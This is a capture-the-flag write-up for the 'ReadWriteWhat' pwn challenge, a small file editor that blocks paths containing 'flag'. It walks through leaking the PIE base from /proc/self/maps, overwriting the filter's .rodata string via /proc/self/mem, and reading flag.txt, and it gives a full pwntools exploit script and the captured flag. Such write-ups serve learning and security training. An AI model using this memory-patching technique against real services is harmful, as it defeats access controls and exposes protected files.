# ReadWriteWhat — Pwn

ReadWriteWhat is a pwn challenge (id 76, dynamic) served at `nc pwn-readwritewhat.challenges.bsides.shellmates.club 11411`. We are given `dist.zip` containing the source `main.c` and the binary `chall`. The statement is very short: "A tiny file editor. View any file, edit any file. Except the flag, of course. The flag is in `flag.txt`." The final flag is `shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}`.

## A file editor that filters the word "flag"

The program is a small command-line file editor with three options: `1. View a file`, `2. Edit a file`, `3. Quit`. The goal is to read `flag.txt`, but a protection blocks any path containing `flag`. The open function is as follows:

```c
static int open_file(int flags) {
    char path[128];
    read_line("Path: ", path, sizeof(path));
    if (strstr(path, "flag")) {
        puts("Nope, not that one.");
        return -1;
    }
    int fd = open(path, flags);
    if (fd < 0) puts("Can't open it.");
    return fd;
}
```

The filter is a simple `strstr(path, "flag")`. It forbids neither the special files under `/proc` nor modifying the process's own memory. The other two functions rely on classic primitives:

- `view_file()` opens with `O_RDONLY`, seeks with `lseek(fd, off, SEEK_SET)`, reads `size` bytes with `read`, then prints the content;
- `edit_file()` opens with `O_WRONLY`, reads an offset and hexadecimal data, then writes with `write(fd, data, n)` at that offset.

The binary is PIE with a canary and Full RELRO, but none of that matters here: this is not a ROP challenge. The only thing that matters is where the literal string `"flag"` used by the filter lives:

```text
$ strings -t x chall | grep -i flag
2014 flag

$ readelf -S chall | grep rodata
[18] .rodata  PROGBITS  0000000000002000 ...
```

The string therefore sits in `.rodata` at file/binary offset `0x2014`. Since the binary is PIE, its runtime address is `base_PIE + 0x2014`.

![Ghidra — decompilation of main() for ReadWriteWhat](img/bsides/ghidra-readwritewhat.png)

*Ghidra screenshot: the file editor menu and the allowed-path handling.*

## Reading our own memory through /proc/self/maps

The idea is to combine two Linux special files. The first, `/proc/self/maps`, is readable through the `View` menu and lists the process's memory regions with their base addresses and the binary path. The second, `/proc/self/mem`, is writable through the `Edit` menu with `O_WRONLY` and exposes the entire memory of the current process. Writing to it modifies the process's bytes, including in a region normally marked read-only such as `.rodata`, because the kernel uses `FOLL_FORCE` for `/proc/self/mem` on the process's private pages.

So the plan has three steps:

1. read `/proc/self/maps` to find the PIE base of `chall`;
2. compute `target = base + 0x2014`;
3. edit `/proc/self/mem` at offset `target` with the bytes `xxxx` (`78787878` in hexadecimal).

From there, `strstr(path, "flag")` finds nothing anymore since the in-memory literal has become `"xxxx"`. We can then open `flag.txt` with `View` and read the flag. The process needs no special privileges to write to its own memory through `/proc/self/mem`, which is exactly what the flag text reminds us.

## Reading the mappings to find the PIE base

The first step is to consume the menu prompt and ask to view `/proc/self/maps` at offset 0 for 4096 bytes:

```python
p.recvuntil(b'> ')
p.sendline(b'1')                # View a file
p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/maps')
p.recvuntil(b'Offset: '); p.sendline(b'0')
p.recvuntil(b'Size: ');  p.sendline(b'4096')
maps = p.recvuntil(b'\n--- end ---')
```

Then we look for the binary's line:

```python
m = re.search(rb'^([0-9a-f]+)-[0-9a-f]+ r--p 00000000 .*?/chall\s*$', maps, re.M)
base = int(m.group(1), 16)
```

Locally, the output looks like this:

```text
555f21ba7000-555f21ba8000 r--p 00000000 ... /tmp/.../chall
555f21ba8000-555f21ba9000 r-xp 00001000 ... /tmp/.../chall
...
```

The first `r--p 00000000` line corresponds to the binary loaded at offset 0: its first address is the PIE base.

## Overwriting the filter in .rodata

Once `target = base + 0x2014` is computed, we go through the `Edit` menu to open `/proc/self/mem` and write at that offset:

```python
target = base + 0x2014
p.recvuntil(b'\n')
p.recvuntil(b'> ')
p.sendline(b'2')                # Edit a file
p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/mem')
p.recvuntil(b'Offset: '); p.sendline(str(target).encode())
p.recvuntil(b'Data (hex): '); p.sendline(b'78787878')  # "xxxx"
# -> Wrote 4 bytes.
```

The `Edit` menu expects hex bytes: `78787878` is therefore parsed as four `0x78` bytes, i.e. ASCII `"xxxx"`. After this write, the filter uses `"xxxx"` in memory and no path contains that substring anymore: `"flag"` is no longer blocked.

## The exploit script

The complete script lives in `challenges/pwn/readwritewhat/solve.py`. It accepts a `local` argument to run the local binary, otherwise it connects to the remote service. It consumes prompts between actions to stay synchronized with the menu, which is essential because the program reprints several lines after each operation.

```python
#!/usr/bin/env python3
"""
ReadWriteWhat (pwn, id 76) — Shellmates BSides Algiers 2k26

Le programme est un editeur de fichiers : "View any file, edit any file",
mais open_file() refuse tout chemin contenant la sous-chaine "flag" (strstr).
Le binaire est PIE mais on peut lire /proc/self/maps pour retrouver sa base.
La chaine litterale "flag" utilisee par strstr se trouve dans .rodata a
l'offset 0x2014. On ouvre /proc/self/mem en ecriture et on remplace ces
4 octets par "xxxx" : le filtre ne matche plus, puis on view flag.txt.
"""
from pwn import *
import sys, os, re

context.log_level = 'info'
os.chdir(os.path.dirname(os.path.abspath(__file__)))

HOST = "pwn-readwritewhat.challenges.bsides.shellmates.club"
PORT = 11411

def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    p = process('./chall') if local else remote(HOST, PORT)

    def menu():
        p.recvuntil(b'> ')

    # 1. Lire /proc/self/maps pour trouver la base PIE du binaire
    menu()
    p.sendline(b'1')
    p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/maps')
    p.recvuntil(b'Offset: '); p.sendline(b'0')
    p.recvuntil(b'Size: ');  p.sendline(b'4096')
    maps = p.recvuntil(b'\n--- end ---')
    m = re.search(rb'^([0-9a-f]+)-[0-9a-f]+ r--p 00000000 .*?/chall\s*$', maps, re.M)
    if not m:
        log.error("Base PIE introuvable dans /proc/self/maps")
        print(maps.decode(errors='replace'))
        sys.exit(1)
    base = int(m.group(1), 16)
    log.success(f"Base PIE: {hex(base)}")

    # 2. Ecrire "xxxx" par-dessus le litteral "flag" dans .rodata (base + 0x2014)
    target = base + 0x2014
    p.recvuntil(b'\n')
    menu()
    p.sendline(b'2')
    p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/mem')
    p.recvuntil(b'Offset: '); p.sendline(str(target).encode())
    p.recvuntil(b'Data (hex): '); p.sendline(b'78787878')  # "xxxx"
    log.info(p.recvuntil(b'\n'))

    # 3. Lire flag.txt : le filtre strstr(path, "flag") ne matche plus
    menu()
    p.sendline(b'1')
    p.recvuntil(b'Path: ');  p.sendline(b'flag.txt')
    p.recvuntil(b'Offset: '); p.sendline(b'0')
    p.recvuntil(b'Size: ');  p.sendline(b'200')
    out = p.recvuntil(b'--- end ---')
    print(out.decode(errors='replace'))
    m = re.search(rb'shellmates\{[^}]+\}', out)
    if m:
        print("FLAG:", m.group().decode())
    p.close()

if __name__ == "__main__":
    main()
```

## Reading flag.txt and confirming the flag

With the filter neutralized, all that remains is to reopen the `View` menu and ask for `flag.txt`:

```python
p.recvuntil(b'> ')
p.sendline(b'1')                # View a file
p.recvuntil(b'Path: ');  p.sendline(b'flag.txt')
p.recvuntil(b'Offset: '); p.sendline(b'0')
p.recvuntil(b'Size: ');  p.sendline(b'200')
out = p.recvuntil(b'--- end ---')
```

The output against the remote service confirms the run:

```text
[+] Base PIE: 0x5576dcf30000
[*] Wrote 4 bytes.
--- 56 bytes ---
shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}

--- end ---
FLAG: shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}
```

Two small things are worth keeping in mind while writing the script: since the binary is PIE, the address of `"flag"` is not `0x2014` but `base + 0x2014`, and without `/proc/self/maps` the write would land nowhere near it. Also, do not forget to drain the output up to the `> ` prompt between actions, otherwise an early `sendline` desynchronizes the exploit. Finally, naive bypasses like `./fla%67.txt` or `fla?.txt` do not work here: `open` performs neither shell expansion nor wildcard matching, the kernel expects the exact filename. It really is the in-memory filter that has to be modified.

## The flag

```text
shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}
```
